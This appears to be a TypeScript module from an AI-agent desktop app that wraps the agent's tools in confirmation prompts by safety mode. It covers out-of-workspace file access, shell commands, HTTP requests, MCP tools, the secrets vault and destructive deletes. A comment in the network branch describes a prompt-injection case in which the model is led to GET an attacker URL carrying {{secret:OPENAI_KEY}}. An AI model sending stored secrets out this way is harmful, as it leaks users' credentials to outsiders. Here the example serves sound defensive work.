/**
 * P1 写工具安全守卫：transport 层对工具集做包装，按安全模式决定 静默执行 / 确认卡。
 *
 * 决策表集中在 GUARDED_TOOLS + 本文件（改分档只动这里）：
 * - fileWrite（writeFile/editFile）：界内静默；界外 strict/relaxed 确认卡、full 静默
 * - fileRead（readLocalFile/searchFiles）：界内静默；界外 strict 确认卡、relaxed/full 静默
 * - imageRead（readImage/viewImages）：本地路径同 fileRead；批量界外路径聚合一张确认卡，附件直通
 * - command（runCommand）：strict/relaxed 确认卡、full 静默；任何模式 Rust 侧写审计日志
 * - network（httpRequest）：GET 静默；非 GET 任何模式确认卡（数据离机通道）
 * - mcp_*（批次 B4）：远程 MCP 工具 strict/relaxed 确认卡（server 名 + 工具名 + 参数摘要），
 *   full 静默放行；「本次会话不再询问」按 server 维度记忆（仅内存）
 * - manageMcp（批次 B5）：全动作 Tier 2 确认卡；create/delete 恒确认（唯一 key 使免打扰失效）
 * - manageSecrets：set/delete 恒确认（确认卡不回显密钥真值）；list 静默
 * - manageSkill.delete / manageThreads.delete：破坏性恒确认（其余动作静默）
 *
 * 路径界内/界外判定走 Rust agent_resolve_path（canonicalize + 根前缀，符号链接也绕不过）；
 * allowOutside 放行参数由本层在确认通过/模式放行后注入，不在工具 inputSchema 暴露（模型够不着）。
 */
import { useAgentConfirmStore } from "@/store/agent-confirm-store";
import { resolveWorkspaceRootForScope, useAgentSettingsStore } from "@/store/agent-settings-store";
import { invoke } from "@tauri-apps/api/core";
import type { Tool } from "ai";
import { parseMcpToolName } from "../mcp/mcp-manager";
import { collectImageTargets, imageRootsFromSettings } from "../tools/image-shared";
import type { ImageReadGrant } from "../tools/image-shared";
import type { AgentScope } from "../tools/registry";
import { WEB_IMAGE_REF } from "./answer-images";

interface GuardVerdict {
  verdict: "in" | "out";
  resolved: string;
  exists: boolean;
  isDir: boolean;
}

type GuardAction = "fileWrite" | "fileRead" | "imageRead" | "command" | "network";

interface GuardSpec {
  action: GuardAction;
  /** 文件类：入参中携带路径的字段名 */
  pathArg: string;
  title: string;
}

const GUARDED_TOOLS: Record<string, GuardSpec> = {
  writeFile: { action: "fileWrite", pathArg: "path", title: "写入工作区外文件" },
  editFile: { action: "fileWrite", pathArg: "path", title: "修改工作区外文件" },
  readLocalFile: { action: "fileRead", pathArg: "path", title: "读取工作区外路径" },
  present: { action: "fileRead", pathArg: "path", title: "交付工作区外文件" },
  searchFiles: { action: "fileRead", pathArg: "subdir", title: "搜索工作区外目录" },
  readImage: { action: "imageRead", pathArg: "path", title: "读取工作区外图片" },
  viewImages: { action: "imageRead", pathArg: "paths", title: "读取工作区外图片" },
  runCommand: { action: "command", pathArg: "", title: "执行命令" },
  httpRequest: { action: "network", pathArg: "", title: "发送网络请求" },
  // 2026-10-22 审计补齐：解压/下载都会写盘，界外写入需确认（zip-slip 已在工具内拒绝）
  extractZip: { action: "fileWrite", pathArg: "destDir", title: "解压 ZIP 到工作区外目录" },
  downloadFile: { action: "fileWrite", pathArg: "savePath", title: "下载文件到工作区外路径" },
};

function cancelledResult() {
  return {
    results: { success: false, message: "用户已拒绝本次操作" },
    meta: { cancelled: true },
  };
}

function guardFailedResult(error: unknown) {
  return {
    results: {
      success: false,
      message: `安全守卫检查失败：${error instanceof Error ? error.message : String(error)}`,
    },
    meta: {},
  };
}

/** 确认卡参数摘要：stringify + 截断，避免长参数刷屏 */
function summarizeArgs(args: unknown, max = 300): string {
  try {
    const text = JSON.stringify(args);
    if (text === undefined) return "";
    return text.length > max ? `${text.slice(0, max)}…` : text;
  } catch {
    return String(args);
  }
}

/** 确认请求（挂起等待用户），同时响应流中止：中止即撤卡并按拒绝处理 */
function requestWithAbort(
  req: { toolName: string; title: string; detail: string; dontAskKey: string },
  signal?: AbortSignal,
  skipSessionAllowlist = false,
): Promise<boolean> {
  if (signal?.aborted) return Promise.resolve(false);
  return new Promise<boolean>((resolve) => {
    let settled = false;
    const settle = (approved: boolean) => {
      if (settled) return;
      settled = true;
      signal?.removeEventListener("abort", onAbort);
      resolve(approved);
    };
    const onAbort = () => {
      if (requestId) useAgentConfirmStore.getState().dropById(requestId);
      settle(false);
    };
    signal?.addEventListener("abort", onAbort, { once: true });
    const { requestId, promise } = useAgentConfirmStore
      .getState()
      .requestConfirmationWithId({ ...req, skipSessionAllowlist });
    promise.then(settle).catch(() => settle(false));
  });
}

interface PreviewArtifact {
  path: string;
  kind?: string;
  verified?: boolean;
}

function previewArtifacts(result: unknown): PreviewArtifact[] {
  if (typeof result !== "object" || result === null || !("results" in result)) return [];
  const results = result.results as { success?: unknown; path?: unknown; changes?: unknown };
  if (results?.success !== true) return [];
  if (Array.isArray(results.changes)) {
    return results.changes.flatMap((change) => {
      if (typeof change !== "object" || change === null) return [];
      const artifact = change as { path?: unknown; kind?: unknown; verified?: unknown };
      return typeof artifact.path === "string"
        ? [{ path: artifact.path, kind: String(artifact.kind ?? ""), verified: artifact.verified === true }]
        : [];
    });
  }
  return typeof results.path === "string" ? [{ path: results.path, verified: true }] : [];
}

async function executeWithPreviewGrantTracking(
  originalExecute: NonNullable<Tool["execute"]>,
  args: Parameters<NonNullable<Tool["execute"]>>[0],
  options: Parameters<NonNullable<Tool["execute"]>>[1],
  action: GuardAction,
  scopeRoot: string | null,
  agentScope: AgentScope,
) {
  const result = await originalExecute(args, options);
  if (action !== "fileWrite" && action !== "command") return result;
  const artifacts = previewArtifacts(result).filter((artifact) => artifact.verified && artifact.kind !== "deleted");
  if (artifacts.length === 0) return result;
  try {
    const root = await invoke<GuardVerdict>("agent_preview_resolve_path", { root: scopeRoot, path: "." });
    for (const artifact of artifacts) {
      const verdict = await invoke<GuardVerdict>("agent_preview_resolve_path", {
        root: scopeRoot,
        path: artifact.path,
      });
      if (verdict.exists) {
        useAgentConfirmStore.getState().recordPreviewGrant(agentScope, root.resolved, verdict.resolved);
      }
    }
  } catch (error) {
    console.warn("登记文件预览授权失败；下次预览仍需重新确认", error);
  }
  return result;
}

export function wrapToolsWithGuard(
  tools: Record<string, Tool>,
  agentScope: AgentScope,
  rootOverride?: string | null,
): Record<string, Tool> {
  const { safetyMode } = useAgentSettingsStore.getState();
  // 共享根 + 按助手覆盖（2026-08-05 拍板）：本 scope 生效根，判界与注入都用它
  const scopeRoot = rootOverride !== undefined ? rootOverride : resolveWorkspaceRootForScope(agentScope);

  const wrapped: Record<string, Tool> = {};
  for (const [name, baseTool] of Object.entries(tools)) {
    const spec = GUARDED_TOOLS[name];
    const originalExecute = baseTool.execute;
    if (typeof originalExecute !== "function") {
      wrapped[name] = baseTool;
      continue;
    }

    // 本地图片外发与本地看图是两种权限。即使已获读取许可，每次反搜仍单独确认。
    if (name === "imageSearch") {
      wrapped[name] = {
        ...baseTool,
        execute: async (args: any, options: any) => {
          if (!args.imagePath && args.attachmentIndex === undefined) return originalExecute(args, options);
          const imageRoots = imageRootsFromSettings();
          let imageGrant: ImageReadGrant | undefined;
          try {
            let source = `本轮第 ${args.attachmentIndex} 张图片附件`;
            if (args.imagePath) {
              const verdict = await invoke<GuardVerdict>("agent_resolve_path", {
                ...imageRoots,
                path: args.imagePath,
                includeAppData: true,
              });
              if (!verdict.exists || verdict.isDir) throw new Error("无法找到要上传的图片文件");
              source = verdict.resolved;
              imageGrant = {
                path: args.imagePath,
                expectedResolved: verdict.resolved,
                allowOutside: verdict.verdict === "out",
              };
            }
            const approved = await requestWithAbort(
              {
                toolName: name,
                title: "将图片上传至 DeepSeek 以图搜图？",
                detail: `${source}\n将发送整张图片${args.region ? "，由 DeepSeek 在指定区域内搜索" : ""}。${args.query ? `\n辅助搜索词：${args.query}` : ""}`,
                dontAskKey: `imageSearch:${crypto.randomUUID()}`,
              },
              options?.abortSignal,
              true,
            );
            if (!approved || options?.abortSignal?.aborted) return cancelledResult();
          } catch (error) {
            return guardFailedResult(error);
          }
          return originalExecute({ ...args, uploadApproved: true, imageGrant, imageRoots }, options);
        },
      };
      continue;
    }

    // 批次 B4：远程 MCP 工具（mcp_ 前缀）——strict/relaxed 确认卡，full 静默放行；
    // 「本次会话不再询问该 server」按 server 维度记忆（dontAskKey=mcpServer:{key}，仅内存不落盘）
    if (name.startsWith("mcp_")) {
      wrapped[name] = {
        ...baseTool,
        execute: async (args: any, options: any) => {
          try {
            if (safetyMode === "full") {
              return await originalExecute(args, options);
            }
            const origin = parseMcpToolName(name);
            const approved = await requestWithAbort(
              {
                toolName: name,
                title: `调用 MCP 工具 ${origin?.originalTool ?? name}`,
                detail: `服务器：${origin?.serverName ?? origin?.serverKey ?? "未知"}\n工具：${origin?.originalTool ?? name}\n参数：${summarizeArgs(args)}`,
                dontAskKey: `mcpServer:${origin?.serverKey ?? name}`,
              },
              options?.abortSignal as AbortSignal | undefined,
            );
            if (!approved) return cancelledResult();
            return await originalExecute(args, options);
          } catch (error) {
            return guardFailedResult(error);
          }
        },
      };
      continue;
    }

    // 批次 B5：manageMcp 全动作 Tier 2 确认；create/delete 恒确认（唯一 key 使「不再询问」失效）
    if (name === "manageMcp") {
      wrapped[name] = {
        ...baseTool,
        execute: async (args: any, options: any) => {
          try {
            const action = String(args?.action ?? "");
            const alwaysConfirm = action === "create" || action === "delete";
            const target = String(args?.name ?? args?.id ?? "");
            const approved = await requestWithAbort(
              {
                toolName: name,
                title: `管理 MCP 服务器（${action || "未知动作"}）`,
                detail: summarizeArgs(args, 500),
                dontAskKey: alwaysConfirm
                  ? `manageMcp:${action}:${crypto.randomUUID()}`
                  : `manageMcp:${action}:${target}`,
              },
              options?.abortSignal as AbortSignal | undefined,
            );
            if (!approved) return cancelledResult();
            return await originalExecute(args, options);
          } catch (error) {
            return guardFailedResult(error);
          }
        },
      };
      continue;
    }

    // 密钥保管箱：set/delete 恒确认（唯一 key）；list 仅返回名称，静默放行。
    // 本工具无读出真值通道，确认卡 detail 不含 value 防回显
    if (name === "manageSecrets") {
      wrapped[name] = {
        ...baseTool,
        execute: async (args: any, options: any) => {
          try {
            const action = String(args?.action ?? "");
            if (action !== "set" && action !== "delete") {
              return await originalExecute(args, options);
            }
            const secretName = String(args?.name ?? "");
            const approved = await requestWithAbort(
              {
                toolName: name,
                title: action === "set" ? `保存密钥「${secretName}」到保管箱` : `从保管箱删除密钥「${secretName}」`,
                detail:
                  action === "set"
                    ? `将把用户提供的密钥真值存入系统凭据管理器（密钥内容不回显），之后以 {{secret:${secretName}}} 引用`
                    : `删除后引用 {{secret:${secretName}}} 的配置将失效`,
                dontAskKey: `manageSecrets:${action}:${crypto.randomUUID()}`,
              },
              options?.abortSignal as AbortSignal | undefined,
            );
            if (!approved) return cancelledResult();
            return await originalExecute(args, options);
          } catch (error) {
            return guardFailedResult(error);
          }
        },
      };
      continue;
    }

    // 笔记写入恒确认（笔记面板铁边界 2026-08-11：AI 落笔前用户过目——确认卡即草稿预览，
    // 唯一 key 使「不再询问」失效）；list/read/toggleStar/export 静默（export 经系统保存对话框，天然有确认）
    if (name === "manageNotes") {
      wrapped[name] = {
        ...baseTool,
        execute: async (args: any, options: any) => {
          try {
            const action = String(args?.action ?? "");
            if (action !== "create" && action !== "update") {
              return await originalExecute(args, options);
            }
            const title = String(args?.title ?? "");
            const contentPreview = String(args?.content ?? "").slice(0, 500);
            const modeText = action === "create" ? "新建笔记" : `修改笔记（${String(args?.mode ?? "append")} 模式）`;
            const approved = await requestWithAbort(
              {
                toolName: name,
                title: `${modeText}${title ? `「${title}」` : ""}`,
                detail: `将写入笔记面板的内容草稿：\n${contentPreview}${String(args?.content ?? "").length > 500 ? "…" : ""}`,
                dontAskKey: `manageNotes:${action}:${crypto.randomUUID()}`,
              },
              options?.abortSignal as AbortSignal | undefined,
            );
            if (!approved) return cancelledResult();
            return await originalExecute(args, options);
          } catch (error) {
            return guardFailedResult(error);
          }
        },
      };
      continue;
    }

    // 破坏性动作恒确认（用户拍板 2026-08-06：删除能力要给，但破坏性操作必问）：
    // manageSkill.delete / manageThreads.delete；其余动作静默
    if (name === "manageSkill" || name === "manageThreads") {
      wrapped[name] = {
        ...baseTool,
        execute: async (args: any, options: any) => {
          try {
            const action = String(args?.action ?? "");
            if (action !== "delete") {
              return await originalExecute(args, options);
            }
            const target = String(args?.skillName ?? args?.threadId ?? "");
            const approved = await requestWithAbort(
              {
                toolName: name,
                title: name === "manageSkill" ? `删除技能「${target}」` : `删除对话（${target}）`,
                detail: summarizeArgs(args, 300),
                dontAskKey: `${name}:delete:${crypto.randomUUID()}`,
              },
              options?.abortSignal as AbortSignal | undefined,
            );
            if (!approved) return cancelledResult();
            return await originalExecute(args, options);
          } catch (error) {
            return guardFailedResult(error);
          }
        },
      };
      continue;
    }

    // 批次 F4：importPaper Tier 2 确认（解析重操作，会拉起 Papers_Converter sidecar 长时间运行）；
    // strict/relaxed 确认、full 静默，同一文件免打扰
    if (name === "importPaper") {
      wrapped[name] = {
        ...baseTool,
        execute: async (args: any, options: any) => {
          try {
            if (safetyMode === "full") {
              return await originalExecute(args, options);
            }
            const filePath = String(args?.filePath ?? "");
            const approved = await requestWithAbort(
              {
                toolName: name,
                title: "解析并导入论文",
                detail: filePath,
                dontAskKey: `importPaper:${filePath}`,
              },
              options?.abortSignal as AbortSignal | undefined,
            );
            if (!approved) return cancelledResult();
            return await originalExecute(args, options);
          } catch (error) {
            return guardFailedResult(error);
          }
        },
      };
      continue;
    }

    // I1：processPaper action=reparse 为破坏性动作（替换正文，译文转陈旧/对齐需重建）→ 恒确认
    // （唯一 key 使「不再询问」失效）；其余动作（status/translate/align）走正常确认流程
    if (name === "processPaper") {
      wrapped[name] = {
        ...baseTool,
        execute: async (args: any, options: any) => {
          try {
            const action = String(args?.action ?? "");
            if (action !== "reparse" || safetyMode === "full") {
              return await originalExecute(args, options);
            }
            const paperId = String(args?.paperId ?? "");
            const approved = await requestWithAbort(
              {
                toolName: name,
                title: "重新解析论文（替换正文）",
                detail: `论文 ${paperId} 将用源文件（PDF 或 XML）重新解析并替换现有正文；已有译文转陈旧（续翻自动更新），句词对齐需重建`,
                dontAskKey: `processPaper:reparse:${crypto.randomUUID()}`,
              },
              options?.abortSignal as AbortSignal | undefined,
            );
            if (!approved) return cancelledResult();
            return await originalExecute(args, options);
          } catch (error) {
            return guardFailedResult(error);
          }
        },
      };
      continue;
    }

    // 破坏性动作恒确认（2026-10-22 审计补齐）：回收站永久删除/恢复、备份恢复、删书
    if (name === "trashManager" || name === "manageSync" || name === "manageBook") {
      wrapped[name] = {
        ...baseTool,
        execute: async (args: any, options: any) => {
          try {
            const action = String(args?.action ?? "");
            const critical =
              (name === "trashManager" && (action === "purge" || action === "empty" || action === "restore")) ||
              (name === "manageSync" && action === "restore") ||
              (name === "manageBook" && action === "delete");
            if (!critical) return await originalExecute(args, options);
            const approved = await requestWithAbort(
              {
                toolName: name,
                title:
                  name === "trashManager"
                    ? `回收站：${action === "purge" ? "永久删除" : action === "empty" ? "清空回收站" : "恢复条目"}`
                    : name === "manageSync"
                      ? "恢复备份（会整体替换当前数据库）"
                      : "删除书籍",
                detail: summarizeArgs(args, 500),
                dontAskKey: `${name}:${action}:${crypto.randomUUID()}`,
              },
              options?.abortSignal as AbortSignal | undefined,
            );
            if (!approved) return cancelledResult();
            return await originalExecute(args, options);
          } catch (error) {
            return guardFailedResult(error);
          }
        },
      };
      continue;
    }

    if (!spec) {
      wrapped[name] = baseTool;
      continue;
    }

    wrapped[name] = {
      ...baseTool,
      execute: async (args: any, options: any) => {
        try {
          let title = spec.title;
          let detail = "";
          let dontAskKey = "";
          // 界外写入时确认通过/模式放行后注入 Rust 侧放行标记
          let grant: Record<string, unknown> = {};
          const imageRoots = spec.action === "imageRead" ? imageRootsFromSettings() : undefined;
          // scope 生效根注入（不进模型 schema，与 allowOutside 同通道）；network 类无根概念
          const baseArgs =
            spec.action === "network"
              ? args
              : spec.action === "imageRead"
                ? { ...args, imageRoots }
                : { ...args, rootOverride: scopeRoot };

          if (spec.action === "imageRead") {
            const singleTarget = name === "readImage" ? (args?.path ?? args?.ref) : undefined;
            const localPaths =
              name === "viewImages"
                ? collectImageTargets(args?.paths, args?.refs)
                    .filter((target) => target.kind === "path")
                    .map((target) => target.value)
                : typeof singleTarget === "string" &&
                    singleTarget &&
                    !singleTarget.startsWith("attachment://") &&
                    !WEB_IMAGE_REF.test(singleTarget)
                  ? [singleTarget]
                  : [];
            if (localPaths.length === 0) {
              return await originalExecute(baseArgs, options);
            }

            const imageGrants: ImageReadGrant[] = [];
            const outside: Array<{ path: string; resolved: string }> = [];
            for (const rawPath of localPaths) {
              const verdict = await invoke<GuardVerdict>("agent_resolve_path", {
                root: imageRoots?.root ?? null,
                path: rawPath,
                additionalRoots: imageRoots?.additionalRoots ?? [],
                includeAppData: true,
              });
              const allowOutside = verdict.verdict === "out";
              imageGrants.push({ path: rawPath, allowOutside, expectedResolved: verdict.resolved });
              if (allowOutside) outside.push({ path: rawPath, resolved: verdict.resolved });
            }
            const imageGrantArgs = name === "readImage" ? { imageGrant: imageGrants[0] } : { imageGrants };
            if (outside.length === 0 || safetyMode !== "strict") {
              return await originalExecute({ ...baseArgs, ...imageGrantArgs }, options);
            }

            const approved = await requestWithAbort(
              {
                toolName: name,
                title: spec.title,
                detail: outside
                  .map((item) => (item.path === item.resolved ? item.path : `${item.path}\n→ ${item.resolved}`))
                  .join("\n"),
                dontAskKey: `${name}:${outside.map((item) => `${item.path}=>${item.resolved}`).join("\n")}`,
              },
              options?.abortSignal as AbortSignal | undefined,
            );
            if (!approved) return cancelledResult();
            return await originalExecute({ ...baseArgs, ...imageGrantArgs }, options);
          }

          if (spec.action === "fileWrite" || spec.action === "fileRead") {
            const rawPath = args?.[spec.pathArg];
            // searchFiles 未指定 subdir 时搜索整个工作区（界内），直通
            if (typeof rawPath !== "string" || !rawPath.trim()) {
              return await originalExecute(baseArgs, options);
            }
            const verdict = await invoke<GuardVerdict>(
              options?.toolCallId === "file-workspace-preview" ? "agent_preview_resolve_path" : "agent_resolve_path",
              { root: scopeRoot, path: rawPath },
            );
            if (verdict.verdict !== "out") {
              return executeWithPreviewGrantTracking(
                originalExecute,
                baseArgs,
                options,
                spec.action,
                scopeRoot,
                agentScope,
              );
            }
            if (spec.action === "fileRead" && options?.toolCallId === "file-workspace-preview") {
              const root = await invoke<GuardVerdict>("agent_preview_resolve_path", { root: scopeRoot, path: "." });
              if (!verdict.exists) {
                useAgentConfirmStore.getState().revokePreviewGrant(agentScope, root.resolved, verdict.resolved);
              } else if (useAgentConfirmStore.getState().hasPreviewGrant(agentScope, root.resolved, verdict.resolved)) {
                const previewGrant = useAgentConfirmStore
                  .getState()
                  .getPreviewGrant(agentScope, root.resolved, verdict.resolved);
                const stat = await invoke<{ modifiedMs?: number; size?: number }>("agent_workspace_stat", {
                  root: scopeRoot,
                  path: rawPath,
                  allowOutside: true,
                  expectedResolved: verdict.resolved,
                });
                const sameIdentity =
                  (previewGrant?.modifiedMs === undefined || stat.modifiedMs === previewGrant.modifiedMs) &&
                  (previewGrant?.size === undefined || stat.size === previewGrant.size);
                if (sameIdentity) {
                  return originalExecute(
                    { ...baseArgs, allowOutside: true, expectedResolved: verdict.resolved },
                    options,
                  );
                }
                useAgentConfirmStore.getState().revokePreviewGrant(agentScope, root.resolved, verdict.resolved);
              }
            }
            if (spec.action === "fileWrite") {
              grant = { allowOutside: true };
            }
            const needConfirm = spec.action === "fileWrite" ? safetyMode !== "full" : safetyMode === "strict";
            if (!needConfirm) {
              // A4：界外读在 relaxed/full 下静默放行，但需注入 allowOutside 过 Rust 侧拦截
              const readGrant =
                spec.action === "fileRead"
                  ? { allowOutside: true, ...(name === "present" ? { expectedResolved: verdict.resolved } : {}) }
                  : grant;
              return executeWithPreviewGrantTracking(
                originalExecute,
                { ...baseArgs, ...readGrant },
                options,
                spec.action,
                scopeRoot,
                agentScope,
              );
            }
            detail = verdict.resolved;
            if (spec.action === "fileRead") grant.expectedResolved = verdict.resolved;
            dontAskKey = `${name}:${verdict.resolved}`;
          } else if (spec.action === "command") {
            if (safetyMode === "full") {
              return executeWithPreviewGrantTracking(
                originalExecute,
                baseArgs,
                options,
                spec.action,
                scopeRoot,
                agentScope,
              );
            }
            detail = String(args?.command ?? "");
            dontAskKey = `runCommand:${detail}`;
          } else {
            // network：非 GET 全模式确认；GET 一般静默，但 URL/headers/body 里出现 {{secret:}} 时
            // 属于密钥外发通道，必须确认（防提示注入让模型 GET attacker/?k={{secret:OPENAI_KEY}}）
            const method = String(args?.method ?? "GET").toUpperCase();
            const hasSecretRef = /\{\{secret:[^}]+\}\}/.test(JSON.stringify(args ?? {}));
            if (method === "GET" && !hasSecretRef) {
              return await originalExecute(baseArgs, options);
            }
            let host = "";
            try {
              host = new URL(String(args?.url ?? "")).host;
            } catch {
              host = "";
            }
            title = hasSecretRef ? `发送含密钥引用的网络 ${method} 请求` : `发送网络 ${method} 请求`;
            detail = `${method} ${String(args?.url ?? "")}${hasSecretRef ? "\n参数含 {{secret:...}} 引用（密钥会随请求外发）" : ""}`;
            dontAskKey = hasSecretRef ? `httpRequest:secret:${crypto.randomUUID()}` : `httpRequest:${method}:${host}`;
          }

          const approved = await requestWithAbort(
            { toolName: name, title, detail, dontAskKey },
            options?.abortSignal as AbortSignal | undefined,
            options?.toolCallId === "file-workspace-preview",
          );
          if (!approved) return cancelledResult();

          // A4：界外读经确认卡放行后同样注入 allowOutside；预览绑定用户批准的原始规范化路径
          const finalGrant =
            spec.action === "fileRead"
              ? {
                  ...grant,
                  allowOutside: true,
                  ...(options?.toolCallId === "file-workspace-preview"
                    ? { expectedResolved: grant.expectedResolved }
                    : {}),
                }
              : grant;
          return executeWithPreviewGrantTracking(
            originalExecute,
            { ...baseArgs, ...finalGrant },
            options,
            spec.action,
            scopeRoot,
            agentScope,
          );
        } catch (error) {
          return guardFailedResult(error);
        }
      },
    };
  }
  return wrapped;
}
